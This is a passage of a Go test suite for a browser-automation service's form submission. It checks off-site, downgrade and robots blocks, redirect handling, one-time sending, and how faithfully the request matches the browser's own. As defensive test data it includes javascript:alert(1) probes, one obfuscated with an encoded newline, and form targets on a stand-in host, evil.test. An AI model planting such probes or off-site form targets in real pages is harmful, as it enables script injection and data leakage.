<button formaction="https://alpha.test:HTTPS/closed/x">go</button><button formaction="java&#10;script:alert(1)">go</button><button formaction="  #part">go</button><button formaction="https://www.alpha.test:HTTPS/ok">go</button><button formaction="ftp://alpha.test/x">go</button>
<button formaction="https://alpha.test:HTTPS/get" formmethod=get>go</button></form>`)
	r.html("www.alpha.test/ok", `GOT IT`)
	p := r.goTo(r.s("alpha.test/"))
	f := r.form(p, "f1")
	if w := f.Buttons[0].Way; w.URL != r.s("alpha.test/") || w.RawAction != "" {
		t.Errorf("%+v", w) // no action: the page itself, whatever its base is
	}
	if w := f.Buttons[4].Way; w.URL != "javascript:alert(1)" || w.RawAction != "javascript:alert(1)" {
		t.Errorf("%+v", w)
	}
	if w := f.Buttons[5].Way; w.URL != r.s("evil.test/")+"#part" || w.RawAction != "#part" {
		t.Errorf("%+v", w)
	}
	for button, want := range map[string]wire.Problem{"f1.b2": {Code: wire.OffSite, Host: "evil.test"}, "f1.b3": {Code: wire.FormInsecure, Host: "alpha.test"}, "f1.b4": {Code: wire.RobotsDisallowed, Host: "alpha.test"},
		"f1.b5": {Code: wire.NotAllowed}, "f1.b6": {Code: wire.OffSite, Host: "evil.test"}, "f1.b8": {Code: wire.NotAllowed}} {
		if no := r.unanswered(f, button, want.Code, wire.SentNo); no.Host != want.Host {
			t.Errorf("%s: %+v", button, no)
		}
	}
	r.unanswered(f, "f1.b9", wire.FormTooLong, wire.SentNo, write(t, f, "a", strings.Repeat("&", 1000)))
	if q := r.snapshot(); q.Title != "form" || q.Generation != p.Generation {
		t.Errorf("the page was left: %+v", q)
	}
	r.submit(f, "f1.b7")
	if got := r.posted("www.alpha.test/ok"); got.header.Get("Origin") != strings.TrimSuffix(r.s("alpha.test/"), "/") {
		t.Errorf("%v", got.header)
	}
	r.never("evil.test")
	r.html("alpha.test/plain", `<form method=post action="https://alpha.test:HTTPS/x"><input name=a><button>go</button></form>`)
	r.unanswered(r.form(r.fresh(r.u("alpha.test/plain")), "f1"), "f1.b1", wire.FormInsecure, wire.SentNo) // the page itself came in the clear
	r.never("alpha.test/x")
	r.never("alpha.test/closed/x")
	r.never("alpha.test/get")
}

// fresh opens an address in a new browser context: a session does not go from https to http.
func (r *srig) fresh(u string) *wire.Page {
	r.t.Helper()
	r.html("beta.test/", `BETA`)
	r.navigate(r.u("beta.test/"))
	return r.navigate(u)
}

const sendForm = `<title>form</title><form action="/send" method=post><input name=a value=secret><button>go</button></form>`

func TestSessionAFormIsSentOnceWhateverTheAnswerIs(t *testing.T) {
	r := newSession(t, sopts{limits: func(c *wire.Claim) { c.ActionMs = 6000 }})
	r.html("alpha.test/landed", `LANDED`)
	r.html("evil.test/landed", `EVIL`)
	to := func(code int, where string) http.HandlerFunc {
		return func(w http.ResponseWriter, _ *http.Request) { w.Header().Set("Location", where); w.WriteHeader(code) }
	}
	same, off := r.s("alpha.test/landed"), r.s("evil.test/landed")
	for i, c := range []struct {
		name   string
		method string
		answer http.HandlerFunc
		code   wire.Code // empty: a page, with these words
		want   string    // or the host, or the detail
		sent   string
		status int
	}{
		{"a page", "post", func(w http.ResponseWriter, _ *http.Request) { fmt.Fprint(w, "<p>THANKS") }, "", "THANKS", "yes", 0},
		{"an error page", "post", func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(500); fmt.Fprint(w, "<p>BROKEN") }, "", "BROKEN", "yes", 0},
		{"303 here", "post", to(303, same), "", "LANDED", "yes", 0},
		{"302 here", "post", to(302, same), "", "LANDED", "yes", 0},
		{"303 to another site", "post", to(303, off), wire.OffSite, "evil.test", "yes", 303},
		{"303 to http", "post", to(303, r.u("alpha.test/landed")), wire.Downgrade, "alpha.test", "yes", 303},
		{"307 here", "post", to(307, same), wire.RedirectResends, "alpha.test", "yes", 307},
		{"308 to another site", "post", to(308, off), wire.RedirectResends, "evil.test", "yes", 308},
		{"307 of a GET", "get", to(307, same), "", "LANDED", "yes", 0},
		{"307 of a GET to another site", "get", to(307, off), wire.OffSite, "evil.test", "yes", 307},
		{"nothing", "post", func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(204) }, wire.NotAPage, "", "yes", 204},
		{"a file", "post", func(w http.ResponseWriter, _ *http.Request) {
			w.Header().Set("Content-Disposition", "attachment; filename=x.bin")
			fmt.Fprint(w, "data")
		}, wire.NotAPage, "", "yes", 200},
		{"silence", "post", func(_ http.ResponseWriter, q *http.Request) { <-q.Context().Done() }, wire.LoadTimeout, "", "unknown", 0},
		{"silence, to a GET", "get", func(_ http.ResponseWriter, q *http.Request) { <-q.Context().Done() }, wire.LoadTimeout, "", "unknown", 0},
		{"a broken connection", "post", func(http.ResponseWriter, *http.Request) { panic(http.ErrAbortHandler) }, wire.LoadFailed, "ERR_HTTP2_PROTOCOL_ERROR", "unknown", 0},
		{"a second question", "post", func(w http.ResponseWriter, q *http.Request) {
			w.Header().Set("Accept-CH", "Sec-CH-UA-Platform-Version")
			w.Header().Set("Critical-CH", "Sec-CH-UA-Platform-Version")
			w.Header().Set("Vary", "Sec-CH-UA-Platform-Version")
			fmt.Fprint(w, "<p>"+q.Method)
		}, wire.AnswerNotShown, "", "yes", 200},
	} {
		at := fmt.Sprintf("alpha.test/send%d", i)
		r.mux.HandleFunc(at, func(w http.ResponseWriter, q *http.Request) {
			w.Header().Set("Content-Type", "text/html")
			c.answer(w, q)
		})
		r.html(fmt.Sprintf("alpha.test/form%d", i), strings.Replace(strings.Replace(sendForm, "/send", fmt.Sprintf("/send%d", i), 1), "post", c.method, 1))
		f := r.formAt(fmt.Sprintf("alpha.test/form%d", i))
		before := len(r.asked("alpha.test/landed"))
		if c.code == "" {
			if p := r.submit(f, "f1.b1"); !strings.Contains(words(p), c.want) {
				t.Errorf("%s: %+v", c.name, p)
			}
			if got := r.received("alpha.test/landed"); c.want == "LANDED" {
				if n := len(got) - before; n != 1 || got[before].body != "" || !strings.HasPrefix(got[before].line, "GET ") {
					t.Errorf("%s: %+v", c.name, got)
				}
			}
		} else {
			no := r.unanswered(f, "f1.b1", c.code, c.sent)
			if no.Status != c.status || c.want != "" && no.Host != c.want && no.Detail != c.want {
				t.Errorf("%s: %+v", c.name, no)
			}
			if len(r.asked("alpha.test/landed")) != before {
				t.Errorf("%s: it was followed", c.name)
			}
		}
		if got := r.received(at); len(got) != 1 || c.method == "post" && got[0].body != "a=secret" || c.method == "get" && !strings.HasSuffix(got[0].line, "?a=secret") {
			t.Errorf("%s: %+v", c.name, got)
		}
		if b := r.back(); b.Title != "form" { // from an answer and from none
			t.Errorf("%s: back is %+v", c.name, b)
		}
	}
	r.never("evil.test")
}

// Over HTTP/1.1 the browser itself sends a request a second time when the connection ends without an answer: the pod lets one go, and cannot
// say how often the website gets it. That is why this is unknown, whatever comes of it.
func TestSessionAFormThatIsTakenAndNotAnswered(t *testing.T) {
	r := newSession(t, sopts{http1: true})
	r.html("alpha.test/", sendForm)
	r.mux.HandleFunc("alpha.test/send", func(w http.ResponseWriter, _ *http.Request) { panic(http.ErrAbortHandler) })
	r.goTo(r.s("alpha.test/"))
	no := r.unanswered(r.formAt("alpha.test/"), "f1.b1", wire.LoadFailed, wire.SentUnknown)
	t.Logf("%+v, asked %d times", no, len(r.asked("alpha.test/send")))
	if n := len(r.asked("alpha.test/send")); n < 1 || n > 2 {
		t.Errorf("%d times", n)
	}
}

func TestSessionThePageOfAnAnswerCannotSendTheFormAgain(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/", sendForm)
	r.mux.HandleFunc("alpha.test/send", func(w http.ResponseWriter, q *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		fmt.Fprintf(w, `<title>%s</title><script>if (!sessionStorage.n) { sessionStorage.n = 1; location.reload() }</script>`, q.Method)
	})
	r.goTo(r.s("alpha.test/"))
	p := r.submit(r.formAt("alpha.test/"), "f1.b1")
	got := r.received("alpha.test/send")
	if len(got) != 2 || got[0].body != "a=secret" || got[1].body != "" || got[1].line != "GET alpha.test/send" || p.Title != "GET" {
		t.Errorf("%+v %+v", got, p)
	}
}

// The page cannot get a word of it: it is left before the request is made. A navigation of its own may still be on its way then, and the form is not
// sent.
func TestSessionAPageThatNavigatesAllTheTimeDoesNotGetInTheWay(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/", strings.Replace(sendForm, "<title>", `<script>setTimeout(() => { let n = 0; setInterval(() => { location.href = '/race?' + n++ }, 3) }, 1200)</script><title>`, 1))
	r.mux.HandleFunc("alpha.test/race", func(w http.ResponseWriter, q *http.Request) { <-q.Context().Done() })
	r.html("alpha.test/send", `GOT IT`)
	f := r.formAt("alpha.test/")
	time.Sleep(1500 * time.Millisecond)
	code, raw := r.send(wire.PathSubmit, message(f, "f1.b1", nil))
	got := r.received("alpha.test/send")
	t.Logf("%d %.300s", code, raw)
	if code == http.StatusOK {
		if len(got) != 1 || got[0].body != "a=secret" || !strings.Contains(string(raw), "GOT IT") {
			t.Errorf("%s %+v", raw, got)
		}
	} else if len(got) > 0 || !strings.Contains(string(raw), `"another_request"`) || !strings.Contains(string(raw), `"sent":"no"`) { // one that it had begun when it was left
		t.Errorf("%s %+v", raw, got)
	}
	for _, x := range r.received("alpha.test/race") {
		if x.body != "" || x.header.Get("Origin") != "" {
			t.Errorf("%+v", x)
		}
	}
}

// A page can have the address of its form fetched ahead. Either the form goes out all the same, or it is said that it did not.
func TestSessionAnAddressThatWasFetchedAhead(t *testing.T) {
	for _, method := range []string{"post", "get"} {
		r := newSession(t, sopts{})
		r.html("alpha.test/", strings.Replace(sendForm, "post", method, 1)+`<script type="speculationrules">{"prefetch":[{"source":"list","urls":["/send","/send?a=secret"],"eagerness":"immediate","expects_no_vary_search":"params"}]}</script>`)
		r.mux.HandleFunc("alpha.test/send", func(w http.ResponseWriter, q *http.Request) {
			w.Header().Set("Content-Type", "text/html")
			w.Header().Set("Cache-Control", "max-age=600")
			w.Header().Set("No-Vary-Search", "params")
			fmt.Fprintf(w, `<p>%s`, q.Method)
		})
		f := r.formAt("alpha.test/")
		time.Sleep(500 * time.Millisecond)
		ahead := len(r.asked("alpha.test/send"))
		if ahead == 0 {
			t.Fatal("nothing was fetched ahead: the test proves nothing")
		}
		code, raw := r.send(wire.PathSubmit, message(f, "f1.b1", nil))
		got := r.received("alpha.test/send")[ahead:]
		t.Logf("%s: fetched ahead %d times, then %d %.200s; %d more", method, ahead, code, raw, len(got))
		if sent := strings.Contains(string(raw), `"sent":"yes"`); method == "post" && (sent != (len(got) == 1 && got[0].body == "a=secret") || len(got) > 1) || strings.Contains(string(raw), `"sent":"no"`) && (method == "get" || len(got) > 0) {
			t.Errorf("%s: %s, and the website got %+v", method, raw, got)
		}
	}
}

// The control of what the pod writes: the browser's own request for the same form with the same values.
func TestSessionTheRequestOfAFormIsTheBrowsersOwn(t *testing.T) {
	r := newSession(t, sopts{})
	const text = "ü 张三 \"q\" 'a' & = + % ~ * - . _ ! ( ) \u00a0 \U0001F600 a/b?c#d"
	const kitchen = `<input type=hidden name="a &quot;b&quot;&#10;c" value="x&#10;y&#13;&#10;z&#13;"><input type=hidden name=_charset_><input type=hidden name=_CHARSET_ value=q><input type=hidden value=nameless><input type=text name="" value=empty>
<label>T <input name=t></label><label>U <textarea name=u>
 first
second</textarea></label><input type=number name=n value=4.50><input type=color name=c><input type=range name=r><input type=date name=d value=2026-12-24><input type=checkbox name=k checked><input type=checkbox name=k value=2><input type=checkbox name=k value=3 checked>
<input type=radio name=o value=1><input name=between value=b><input type=radio name=o value=2 checked><select name=s><option disabled selected>none</option><option>a  b</option></select><select name=s2><option value="">x</option><option>y</option></select>
<select name=m multiple><option selected>1<option>2<option selected value=>3</select><input type=file name=f><input type=file name=fs multiple><output name=out>9</output><fieldset name=fi><legend><input name=inleg value=1></legend></fieldset><fieldset disabled><legend><input name=stays value=1></legend><input name=goes></fieldset>
<input type=password name=p><input type=search name=q readonly value=ro><button name=no value=1>x</button><input type=submit name=no2><input type=image name=no3><object name=ob></object>`
	const enc = `enctype="multipart/form-data"`
	fill := func(f *wire.Form) (v []wire.Value) {
		for _, d := range f.Fields {
			switch d.Name {
			case "t":
				v = append(v, wire.Value{Field: d.Field, Text: text})
			case "u":
				v = append(v, wire.Value{Field: d.Field, Text: "one\ntwo\r\nthree\n" + text})
			case "s2":
				v = append(v, wire.Value{Field: d.Field, Chosen: []int{1}})
			}
		}
		return v
	}
	cases := []struct{ name, form, button string }{
		{"urlencoded", `<form action="/to" method=post>` + kitchen + `<button name=go value="1&#10;2">x</button>`, "go"},
		{"multipart", `<form action="/to" method=post ` + enc + `>` + kitchen + `<button name=go value="1&#10;2">x</button>`, "go"},
		{"get", `<form action="/to?old=1&older#frag" method=get>` + kitchen + `<button name=go value=1>x</button>`, "go"},
		{"get, multipart", `<form action="/to" ` + enc + `>` + kitchen + `<button name=go>x</button>`, "go"},
		{"the first button among the fields", `<form action="/to" method=post><input name=a><button name=go value=x>x</button><input name=b><button name=go2>x</button>`, "go"},
		{"a button without a value", `<form action="/to" method=post><input name=t><input type=submit name=go>`, "go"},
		{"a button with an empty value", `<form action="/to" method=post><input name=t><input type=submit name=go value="">`, "go"},
		{"a button without a name", `<form action="/to" method=post><input name=t><input type=submit id=go>`, ""},
		{"an image", `<form action="/to" method=post><input name=t><input type=image name=go value=v>`, "go"},
		{"an image without a name", `<form action="/to" method=post><input name=t><input type=image id=go>`, ""},
		{"a button's own way", `<form action="/no" method=get><input name=t><button name=go formaction="/to?x=1" formmethod=post formenctype="multipart/form-data">x</button>`, "go"},
		{"a button that says get", `<form action="/no" method=post><input name=t><button name=go formaction="/to" formmethod=get>x</button>`, "go"},
		{"nothing", `<form action="/to" method=post><input value=1><button id=go>x</button>`, ""},
		{"nothing, multipart", `<form action="/to" method=post ` + enc + `><input value=1><button id=go>x</button>`, ""},
		{"nothing, get", `<form action="/to?x=1"><input value=1><button id=go>x</button>`, ""},
		{"fields from outside", `<form action="/to" method=post id=me><input name=a value=1></form><input form=me name=b value=2><form action="/no"><input form=me name=c value=3></form><button form=me name=go>x</button><form>`, "go"},
		{"accept-charset", `<form action="/to" method=post accept-charset="utf-8"><input type=hidden name=_charset_ value=x><input name=t><button name=go>x</button>`, "go"},
		{"no action", `<form method=post><input name=t><button name=go>x</button>`, "go"},
		{"no action but a place in the page", `<form action="#part" method=post><input name=t><button name=go>x</button>`, "go"}, // to go there from the page is no request at all
	}
	boundary := regexp.MustCompile(`----WebKitFormBoundary[A-Za-z0-9]{16}`)
	for i, c := range cases {
		at := fmt.Sprintf("alpha.test/n%d", i)
		target := strings.ReplaceAll(strings.ReplaceAll(c.form, "/to", fmt.Sprintf("/to%d", i)), "/no", "/wrong")
		show := func(w http.ResponseWriter, q *http.Request) {
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprint(w, `<!doctype html><title>answer</title>`)
		}
		r.mux.HandleFunc(fmt.Sprintf("alpha.test/to%d", i), show)
		page := func(script string) http.HandlerFunc {
			return func(w http.ResponseWriter, q *http.Request) {
				if q.Method == "POST" {
					show(w, q)
					return
				}
				w.Header().Set("Content-Type", "text/html; charset=utf-8")
				fmt.Fprint(w, `<!doctype html><title>form</title>`+target+`</form>`+script)
			}
		}
		r.mux.HandleFunc(at+"/own", page(`<script>const by = (n) => document.querySelector('[name=' + n + ']'), f = document.forms[0];
if (by('t')) by('t').value = `+fmt.Sprintf("%q", text)+`; if (by('u')) by('u').value = 'one\ntwo\r\nthree\n' + `+fmt.Sprintf("%q", text)+`; if (by('s2')) by('s2').selectedIndex = 1;
addEventListener('load', () => setTimeout(() => f.requestSubmit(document.querySelector('#go, [name=go]')), 50))</script>`))
		r.mux.HandleFunc(at+"/ours", page(""))
		sentTo := func(from string) string {
			if strings.HasPrefix(c.name, "no action") {
				return at + from
			}
			return fmt.Sprintf("alpha.test/to%d", i)
		}
		last := func(from string) received {
			got := r.received(sentTo(from))
			if len(got) == 0 {
				t.Fatalf("%s: nothing came from %s", c.name, from)
			}
			return got[len(got)-1]
		}
		r.navigate(r.s(at + "/own"))
		own := last("/own")
		f := r.form(r.navigate(r.s(at+"/ours")), "f1")
		button := ""
		for _, b := range f.Buttons {
			if b.Name == c.button {
				button = b.Button
			}
		}
		if p := r.submit(f, button, fill(f)...); p.Title != "answer" {
			t.Errorf("%s: %+v", c.name, p)
		}
		ours := last("/ours")
		for _, x := range []*received{&own, &ours} {
			b := boundary.FindString(x.header.Get("Content-Type"))
			if b != "" {
				x.body = strings.ReplaceAll(x.body, b, "BOUNDARY")
				x.header.Set("Content-Type", strings.ReplaceAll(x.header.Get("Content-Type"), b, "BOUNDARY"))
			}
			x.line = strings.TrimSuffix(strings.TrimSuffix(x.line, "/own"), "/ours")
		}
		if ours.line != own.line || ours.body != own.body {
			t.Errorf("%s:\nthe pod     %s %q\nthe browser %s %q", c.name, ours.line, ours.body, own.line, own.body)
		}
		for _, h := range []string{"Content-Type", "Origin", "Accept", "User-Agent", "Upgrade-Insecure-Requests", "Content-Length"} {
			if ours.header.Get(h) != own.header.Get(h) {
				t.Errorf("%s: %s is %q, the browser's %q", c.name, h, ours.header.Get(h), own.header.Get(h))
			}
		}
	}
	r.never("alpha.test/wrong")
}

func TestSessionTheAnswersOfASubmitSayWhatBecameOfIt(t *testing.T) {
	r := newSession(t, sopts{limits: func(c *wire.Claim) { c.ActionMs = 8000 }})
	r.html("alpha.test/", sendForm)
	came, stop := make(chan bool, 1), make(chan bool)
	r.mux.HandleFunc("alpha.test/send", func(w http.ResponseWriter, _ *http.Request) { came <- true; <-stop })
	defer close(stop)
	r.goTo(r.s("alpha.test/"))
	f := r.formAt("alpha.test/")
	done := make(chan wire.Problem)
	go func() { done <- r.unanswered(f, "f1.b1", wire.SessionEnded, wire.SentUnknown) }()
	<-came
	r.unanswered(f, "f1.b1", wire.Busy, wire.SentNo) // this one is not
	r.pod.End(wire.EndIdle)                          // while the website has it
	if no := <-done; no.Ended != wire.EndIdle {
		t.Errorf("%+v", no)
	}
	r.unanswered(f, "f1.b1", wire.SessionEnded, wire.SentNo) // begun when it was over already
	r.once("alpha.test/send")
}
